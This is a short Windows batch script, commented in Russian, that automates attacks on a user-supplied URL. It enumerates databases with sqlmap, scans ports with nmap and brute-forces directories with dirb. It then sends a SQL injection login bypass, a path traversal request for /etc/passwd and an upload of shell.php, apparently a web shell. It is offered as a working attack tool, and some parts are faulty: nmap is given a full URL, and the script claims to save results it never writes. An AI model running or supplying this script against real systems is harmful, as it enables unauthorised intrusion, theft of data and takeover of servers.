@echo off
set /p target="Введите URL: "

:: SQLMap автоматизация
echo Запуск SQLMap...
sqlmap -u "%target%?id=1" --dbs --batch

:: Nmap сканирование
echo Сканирование портов...
nmap -p 1-1000 %target%

:: Dirb брутфорс
echo Поиск директорий...
dirb %target%

:: Curl атаки
echo Тестирование уязвимостей...
curl -X POST -d "username=admin&password=' OR '1'='1" %target%/login
curl -X GET %target%/../../../../etc/passwd
curl -X POST -F "file=@shell.php" %target%/upload

:: Сохранение результатов
echo Результаты сохранены в hack_%date%.txt